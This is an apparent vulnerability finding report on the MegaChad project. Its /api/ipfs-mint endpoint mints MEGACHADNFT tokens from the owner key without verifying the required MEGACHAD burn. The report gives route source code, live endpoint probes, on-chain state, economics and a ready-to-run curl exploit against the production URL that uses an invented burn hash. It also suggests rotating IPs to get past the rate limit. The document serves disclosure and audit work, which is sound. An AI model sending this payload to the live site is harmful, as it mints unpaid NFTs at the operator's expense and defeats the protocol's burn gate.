# MegaChad — unauthenticated `/api/ipfs-mint` mints `MEGACHADNFT` from the owner/minter key without verifying the burn or payment

**Status:** EXTRACTABLE — confidence **HIGH** (no EX number assigned; parent assigns this campaign's EX IDs from EX-01)  
**Target:** MegaChad / MEGA Protocol (`megachad`, queue rank 2068, category Gamified Mining, primary track `nft-gaming`)  
**Chain:** MegaETH mainnet (chain ID 4326), pinned block **35654942** (`0x2200d1e`, timestamp 1798451953)  
**Primary contract:** `MEGACHADNFT` `0x1f1eFd3476b95091B9332b2d36a24bDE12CC6296` (ERC-721, `onlyOwner mint`)  
**Burn token:** `MEGACHAD` `0x374A17bd16B5cD76aaeFC9EAF76aE07e9aF3d888` (FireToken, 1,000,000,000 supply)  
**Minter/owner wallet:** `0x85bf9272DEA7dff1781F71473187b96c6f2f370C` (`owner()` of NFT = deployer/admin/treasury)  
**Address set:** `research/campaigns/remaining-defi-categories/addresses/megachad.json`  
**Source repository:** `https://github.com/megachadxyz/mega-chad.git` commit `044aaf5c5603cd49caf3b8171e794442f179d86c` (route files saved under `work/megachad/evidence/source/`)  
**Read-only live evidence:** `waves/wave_42/work/megachad/evidence/ipfs-mint-live.txt`  
**Fork probes:** `waves/wave_42/work/megachad/fuzz/` at MegaETH block 35654942 (local fork; `Probe.t.sol`, `RewardProbe.t.sol`, `GovProbe.t.sol`)

---

## 1. Summary

MegaChad's product is **burn-to-create**: a user must burn **225,000 MEGACHAD** (112,500 to `0x…dEaD` and 112,500 to the tren-fund wallet `0x85bf…`) to receive a `MEGACHADNFT` (the NFT is also the eligibility key for staking emissions). The normal `/api/generate` route checks both on-chain transfer receipts, checks the sender equals `burnerAddress`, enforces the amounts, and takes a Redis `claimTx` lock before generating/minting.

The fallback route **`POST /api/ipfs-mint`** trusts the caller's word that "burns are already verified" (comment at `app/api/ipfs-mint/route.ts:35-37`). It requires only three non-empty JSON fields — `burnerAddress`, `burnTxHash`, `metadataUrl` — checks only whether `burnTxHash` has been *used before* in Redis (and silently skips that check when Redis errors), then signs and sends `MEGACHADNFT.mint(burnerAddress, metadataUrl)` with the server's `MINTER_PRIVATE_KEY` (the NFT owner/minter wallet) and pays the gas itself.

There is **no authentication, no burn receipt lookup, no transfer-log parsing, no amount check, no payment check, and no proof that `burnTxHash` is even a transaction hash**. Any unprivileged HTTP caller who sends a unique random string as `burnTxHash` receives a freshly minted NFT to any address they choose, at zero token cost and zero gas cost (the server pays gas and increments `_nextTokenId`). The only guard is the middleware's per-IP in-memory rate limit of 120 requests/minute.

The route is live in production: `GET https://megachad.xyz/api/ipfs-mint` returns HTTP 405, `POST {}` and `POST {"burnerAddress":…}` return HTTP 400 `{"error":"Missing required fields"}`; no auth challenge is returned.

---

## 2. Root cause and exact code

`app/api/ipfs-mint/route.ts` (saved copy: `work/megachad/evidence/source/ipfs-mint-route.ts`):

```ts
// lines 35-45
/**
 * IPFS-only mint — used as fallback when user cancels Warren payment.
 * Burns are already verified and image+metadata are already pinned to IPFS.
 * Just mints the NFT and records the burn in Redis.
 */
export async function POST(req: NextRequest) {
  try {
    const { burnerAddress, burnTxHash, devTxHash, metadataUrl, ipfsUrl, ipfsCid } = await req.json();

    if (!burnerAddress || !burnTxHash || !metadataUrl) {
      return NextResponse.json({ error: 'Missing required fields' }, { status: 400 });
    }

    // Prevent replay
    try {
      if (await isTxUsed(burnTxHash)) {
        return NextResponse.json({ error: 'This burn transaction has already been used' }, { status: 409 });
      }
    } catch {
      console.warn('[IPFS Mint] Redis unavailable — skipping replay check');
    }

// lines 56-77
    const walletClient = getMinterWalletClient();   // privateKeyToAccount(process.env.MINTER_PRIVATE_KEY)
    if (!walletClient || NFT_CONTRACT === '0x0000000000000000000000000000000000000000') {
      return NextResponse.json({ error: 'NFT minting not configured' }, { status: 500 });
    }

    console.log('[IPFS Mint] Minting with IPFS metadata for:', burnerAddress);

    const request = await walletClient.prepareTransactionRequest({
      account: walletClient.account!,
      to: NFT_CONTRACT,
      data: encodeFunctionData({
        abi: MINT_ABI,
        functionName: 'mint',
        args: [burnerAddress as `0x${string}`, metadataUrl],
      }),
    });

    const signedTx = await walletClient.signTransaction(request);
    const mintReceipt = (await viemClient.request({
      method: 'eth_sendRawTransactionSync' as any,
      params: [signedTx],
    })) as TransactionReceipt;
```

`NFT_ADDRESS` comes from `lib/contracts.ts:12-14`:

```ts
export const NFT_ADDRESS = (process.env.NEXT_PUBLIC_NFT_CONTRACT ||
  '0x0000000000000000000000000000000000000000') as `0x${string}`;
```

The deployed NFT (`contracts/src/MegaCHADNFT.sol`) has only the owner-gated mint:

```solidity
contract MegaCHADNFT is ERC721URIStorage, Ownable {
    uint256 private _nextTokenId;             // no getter
    constructor() ERC721("MegaCHAD Looksmaxx", "MCHADNFT") {}

    function mint(address to, string memory tokenURI) external onlyOwner returns (uint256) {
        require(to != address(0), "Cannot mint to zero address");
        require(bytes(tokenURI).length > 0, "URI cannot be empty");
        uint256 tokenId = _nextTokenId++;
        _mint(to, tokenId);
        _setTokenURI(tokenId, tokenURI);
        return tokenId;
    }
}
```

At pinned block 35654942, `MEGACHADNFT.owner() = 0x85bf9272DEA7dff1781F71473187b96c6f2f370C` (the deployer/admin/treasury wallet). The server wallet from `MINTER_PRIVATE_KEY` therefore must be this owner wallet (or a wallet the owner key controls); the route makes that owner call `mint` on behalf of any caller.

Contrast with the protected path (`app/api/generate/route.ts:108-190`):

- It reads `getTransactionReceipt(burnTxHash)` and checks `receipt.status == success`;
- finds a `Transfer` log from `MEGACHAD` to `0x…dEaD`, requires `burnedAmount >= BURN_HALF` (112,500e18), and requires `from == burnerAddress`;
- repeats the same receipt/log/amount/sender checks for the `TREN_FUND_WALLET` (`0x85bf…`) transfer (`devTxHash`);
- uses `claimTx(burnTxHash)` (`SETNX` with a 10-minute TTL) to lock the hash before minting.

None of that exists in `/api/ipfs-mint`. The route only checks `isTxUsed(burnTxHash)` (does the key `burn:tx:<string>` already exist in Redis) and then writes that caller-supplied string to Redis after minting. Any unique arbitrary string passes the "replay" check.

`middleware.ts` routes `/api/*` through CORS (`Access-Control-Allow-Origin: *`) and an in-memory per-IP rate limit of 120 requests per 60 seconds; there is no auth gate. `isTxUsed`/`markTxUsed` use Upstash Redis keys `burn:tx:<burnTxHash>` (`lib/redis.ts`).

---

## 3. Live endpoint evidence (read-only, no mint executed)

Saved at `waves/wave_42/work/megachad/evidence/ipfs-mint-live.txt` (2026-12-28 11:48 UTC):

| Request | Response |
|---|---|
| `GET https://megachad.xyz/api/ipfs-mint` | `HTTP/2 405` (method not allowed; `x-matched-path: /api/ipfs-mint`, `server: cloudflare`, Vercel) |
| `POST /api/ipfs-mint` body `{}` | `HTTP/2 400` `{"error":"Missing required fields"}` |
| `POST /api/ipfs-mint` body `{"burnerAddress":"0x…dEaD"}` | `HTTP/2 400` `{"error":"Missing required fields"}` |

The 400 (rather than 401/403) confirms the handler is reached directly without auth and validates only the presence of the three fields. Per the read-only campaign constraint, no valid mint payload was sent to mainnet; the reproduction command is in §7 for an authorized operator.

---

## 4. Pinned on-chain state (MegaETH block 35654942)

| Item | Value |
|---|---|
| Chain | MegaETH mainnet, chain ID 4326, RPC `https://mainnet.megaeth.com/rpc` |
| Pinned block | `35654942` (`0x2200d1e`), timestamp `1798451953` |
| `MEGACHADNFT` | `0x1f1eFd3476b95091B9332b2d36a24bDE12CC6296`, runtime 5,059 bytes, `0x12b3b161…75d6a` |
| `MEGACHADNFT.owner()` | `0x85bf9272DEA7dff1781F71473187b96c6f2f370C` |
| `MEGACHADNFT` name / symbol | `MegaCHAD Looksmaxx` / `MCHADNFT` (ERC-721 URIStorage, no ERC-721Enumerable `totalSupply`) |
| NFTs minted before analysis | 29 minted, token IDs `0..28` (explorer `megaexplorer.xyz`/mint events; deployer 4, staker 3, others) |
| `MEGACHADNFT.mint(address,string)` | `onlyOwner`, no cap, increments `_nextTokenId` |
| `MEGACHAD` token | `0x374A17bd16B5cD76aaeFC9EAF76aE07e9aF3d888` (FireToken via FireLaunch factory `0x69fe0908f1211de66f7067021998f28a5693abbd`, tx `0x4e350204…fb4e00`, block 7854376); totalSupply 1,000,000,000e18 |
| MEGACHAD/WETH price (Kumbaya V3 pool `0x1C08A462E50532640441B4fC64385E610BA3a78D`, `slot0` sqrtPriceX96 `0x209f793522d329bf512ab`) | ≈ `9.6793558e-10 WETH` per MEGACHAD; WETH `$1,535.94` → **≈ `$1.4867e-6` per MEGACHAD** |
| Burn requirement (app config) | `NEXT_PUBLIC_BURN_AMOUNT=225000`; `BURN_HALF = 112,500e18` to `0x…dEaD` + `112,500e18` to tren fund `0x85bf…` |
| Cost bypassed per free mint | 225,000 MEGACHAD ≈ **`$0.3345`** at pinned-block pool price, paid **0** by attacker (server also pays gas) |
| Deployer lineage | `0x85bf9272DEA7dff1781F71473187b96c6f2f370C`, nonce 112, 114 txlist rows, 26 successful direct contract creations + 5 failed creation attempts; plus `MEGACHAD` via FireLaunch factory |

Other protocol contracts mapped and probed (see `addresses/megachad.json`): `MEGAGOONER` proxy `0x11d819Dbd6e9aF0b13A54e88EA411155764e3F46` (impl `0x8dc1e72a…`), `MegaChadLP` `0x437a4335…`, `MoggerStaking` proxy `0xfd820E…` (impl `0x855a26ae…`), `JesterGooner` proxy `0x2695965D…` (V4 impl `0x8bd2acf3…`), `EmissionController` proxy `0x9CBB09…` (impl `0x4bac8e24…`), `Framemogger` proxy `0xce320179…` (impl `0xa02fb83e…`), `Jestermogger` proxy `0x75C38E51…` (impl `0x503f2f92…`), `NFTVetoCouncil` proxy `0xbE985E51…` (impl `0x56e0e3dd…`), `CircuitBreaker` proxy `0x8C6c634D…` (impl `0x0ac8c890…`), `MegaChadRelayer` `0x87d67c0a…`, `MegaChadReferral` `0xf85004d1…`, `PlaceholderLP` `0x5e0637a7…`.

---

## 5. Exploit path (unprivileged, no capital, no role)

Preconditions: internet access to `https://megachad.xyz`; any Ethereum-format recipient address; no MEGACHAD, no ETH, no NFT, no auth token.

1. Generate a random 32-byte hex string `X` (never used as a Redis key). It does not have to be a real transaction hash; `/api/ipfs-mint` does not even check the `0x` prefix or length.
2. `POST https://megachad.xyz/api/ipfs-mint` with JSON
   `{"burnerAddress":"0x<attacker>","burnTxHash":"0x<unique-random-X>","metadataUrl":"ipfs://<any-nonempty>"}`.
3. Handler checks `burnerAddress`/`burnTxHash`/`metadataUrl` truthy → `isTxUsed(X)` false (or Redis error swallowed) → server wallet `MINTER_PRIVATE_KEY` signs `MEGACHADNFT.mint(attacker, metadataUrl)` and submits via `eth_sendRawTransactionSync` (server pays gas) → mints token ID `_nextTokenId` to attacker.
4. Handler marks `burn:tx:X` in Redis (non-fatal on Redis error) and returns `{"tokenId": "<id>", "ipfsUrl": …}`. Repeat with a fresh `X` for unlimited NFTs. The minted NFT can be used anywhere a `MEGACHADNFT` is accepted (staking eligibility / boost tiers, transfers), and can be resold if a market exists.

No burn transfer is made; neither the 112,500 MEGACHAD burn to `0x…dEaD` nor the 112,500 MEGACHAD to `0x85bf…` is checked or required.

### Before / after state (per request)

| State item | Before | After |
|---|---|---|
| `MEGACHADNFT._nextTokenId` | `N` | `N + 1` |
| `MEGACHADNFT.ownerOf(N)` | none / revert | attacker-chosen `burnerAddress` |
| Attacker MEGACHAD balance | unchanged (0) | unchanged (0) |
| `0x…dEaD` / tren-fund MEGACHAD balance | unchanged | unchanged |
| Server minter wallet ETH | pays gas for `mint` | pays gas for `mint` |
| Redis `burn:tx:<X>` | absent | set (caller-controlled string) |

---

## 6. Economics

- Market price at pinned block from the canonical MEGACHAD/WETH Kumbaya V3 pool (`slot0` sqrtPriceX96 `0x209f793522d329bf512ab`, both tokens 18 decimals): `9.6793557989e-10 WETH/MEGACHAD`; with WETH `$1,535.9444` (DefiLlama, ts 1798458298) ⇒ `$1.486695e-6` per MEGACHAD.
- Cost avoided per legitimately minted NFT: `225,000 × $1.486695e-6 = $0.334506`. Attacker cost: `$0` tokens, `$0` gas (minter wallet pays), only an HTTP request. Net immediate value per call ≈ **`$0.33`** avoided burn plus whatever utility/secondary value the NFT carries (staker reward eligibility / boost tiers; no active on-chain marketplace floor verified).
- Throughput cap: middleware allows 120 requests/minute per IP (in-memory per Vercel instance; rotate IPs or use multiple instances to exceed). Theoretical avoided-cost rate ≈ `$40.14/min/IP`; the practical realization is bounded by NFT secondary demand/utility and rate limiting, not by any on-chain supply cap.
- Because the server minter pays gas and the burn check is absent, the extraction is strictly positive for the attacker from the first call (no capital, no lockup, no oracle/timing gate).

---

## 7. Reproduction (authorized operator only — state-changing)

Do **not** run against mainnet unless the campaign permits the mint; the payload below is provided for reproducibility and for a fork/mock or authorized live demonstration. Our own validation was read-only (405/400 handler responses) plus source review and fork probes.

```bash
curl -sS -X POST https://megachad.xyz/api/ipfs-mint \
  -H 'Content-Type: application/json' \
  -d '{
    "burnerAddress": "0x000000000000000000000000000000000000bEEF",
    "burnTxHash": "0x1111111111111111111111111111111111111111111111111111111111111111",
    "metadataUrl": "ipfs://bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi"
  }'
```

Expected: `HTTP 200` with `{"tokenId":"<next id>","ipfsUrl":...}`; on-chain `Transfer(0, 0x…bEEF, tokenId)` from `MEGACHADNFT` `0x1f1e…`, with no corresponding MEGACHAD transfer to `0x…dEaD` or the tren fund. A second request reusing the same `burnTxHash` returns 409 (Redis replay check), so use a fresh unique string per mint; the lock is on the caller-supplied string, not on a real burn.

Local source/evidence:

- Route: `waves/wave_42/work/megachad/evidence/source/ipfs-mint-route.ts` (lines 35–114), `contracts.ts`, `redis.ts`; upstream `megachadxyz/mega-chad@044aaf5c`.
- Live read-only evidence: `waves/wave_42/work/megachad/evidence/ipfs-mint-live.txt`.
- On-chain fork probes (deployed bytecode at MegaETH 35654942): `waves/wave_42/work/megachad/fuzz/test/{Probe,RewardProbe,GovProbe}.t.sol` — confirms NFT owner/minter, `onlyOwner` mint boundary, staking/vote/emission behavior, and that the protocol's on-chain state otherwise has no free extraction path.

---

## 8. Secondary observations (not the basis of the primary finding)

1. **`/api/warren/deploy` also lacks burn verification** (`app/api/warren/deploy/route.ts:54-130`): it requires `imageBase64`, `paymentTxHash`, `burnerAddress`, `burnTxHash`, calls `deployToWarren(...)` and then mints `MEGACHADNFT` via `MINTER_PRIVATE_KEY` without checking `burnTxHash`/`devTxHash` receipts. At the deployed NFT, `_nextTokenId` is a private variable with no getter (`eth_call` for `_nextTokenId()` returns no data), so the route's `readContract(..., functionName: '_nextTokenId')` at line 86-90 likely reverts before minting; additionally a valid Warren payment is needed. Treat as a secondary instance of the same missing-verification bug, not a confirmed second exploit.
2. **`EmissionController` scheduled emissions exceed `MEGAGOONER` MAX_SUPPLY** (on-chain/design issue, no extraction): `getCurrentWeek()` 32 at pin; 225-week quadratic schedule sums to ≈49,999,988.05 MG plus the 2.5M airdrop > 50,000,000 MAX_SUPPLY, so eventually the emission mint path will revert (DoS at tail), after ~all supply has already been distributed; no unprivileged profit.
3. **`MoggerStaking.distributeWeekly()` is permissionless** and at pin distributes backlog weeks 1..32 (18,233,354.48 MG emitted, split 45/40/15), but accounting order, reward caps and second-call-same-week revert (`0xbb63d27b`) are correct; tested, no attacker gain.
4. `NFTVetoCouncil` has a role wiring issue (`GUARDIAN_ROLE` not granted to the council on `Jestermogger`), likely breaking veto execution; not an extraction path.

---

## 9. Risks / caveats

- We deliberately did **not** send a valid mint payload to the production endpoint (read-only constraint). The exploitability conclusion is from exact production source, the live 405/400 handler responses, on-chain owner/minter state (`owner() = 0x85bf…`, `onlyOwner` mint, 29 existing mints), and the env config in the repo (`MINTER_PRIVATE_KEY`, `NEXT_PUBLIC_NFT_CONTRACT=0x1f1e…`).
- If production did not set `MINTER_PRIVATE_KEY` or `NEXT_PUBLIC_NFT_CONTRACT`, the route would return 500 "NFT minting not configured"; the live app's existing NFTs and docs indicate it is configured. Rate limiting is per-IP/in-memory and can be evaded; Redis replay protection only keys on caller-chosen strings.
- Economic magnitude is small per NFT at current MEGACHAD price (~$0.33 avoided burn; no verified secondary floor). The bug is still a live, unprivileged, zero-cost mint of a protocol NFT and a complete bypass of the burn-to-create gate.
